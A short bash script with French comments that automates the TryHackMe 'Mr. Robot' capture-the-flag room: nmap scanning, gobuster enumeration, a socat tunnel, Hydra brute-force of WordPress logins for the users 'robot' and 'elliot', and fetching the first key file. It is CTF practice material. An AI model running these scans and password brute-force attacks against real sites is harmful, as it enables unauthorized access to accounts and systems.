#!/bin/bash
# Script d'automatisation Mr. Robot CTF TryHackMe

TARGET_IP="$1"
WORDLIST="fsocity.dic"
UNIQ_WORDLIST="fsocity_unique.dic"
USER1="robot"
USER2="elliot"
PORT=8080

# 1. Scan Nmap
nmap -p- -A $TARGET_IP -oN nmap.txt

# 2. Enumération Web
gobuster dir -u http://$TARGET_IP/ -w $WORDLIST -o gobuster.txt

# 3. Nettoyage de la wordlist
sort $WORDLIST | uniq > $UNIQ_WORDLIST

# 4. Tunnel socat
socat TCP-LISTEN:$PORT,fork TCP:$TARGET_IP:80 &
echo "Tunnel socat lancé sur localhost:$PORT vers $TARGET_IP:80"

# 5. Bruteforce WordPress
hydra -l $USER1 -P $UNIQ_WORDLIST -s $PORT -t 4 localhost http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:S=Dashboard"
hydra -l $USER2 -P $UNIQ_WORDLIST -s $PORT -t 4 localhost http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:S=Dashboard"

# 6. Recherche de clés
curl http://$TARGET_IP/key-1-of-3.txt

# 7. Astuces
# - Adapter le paramètre de succès Hydra selon la réponse WordPress
# - Vérifier les utilisateurs dans les articles, commentaires, et URLs /author/

# Fin du script

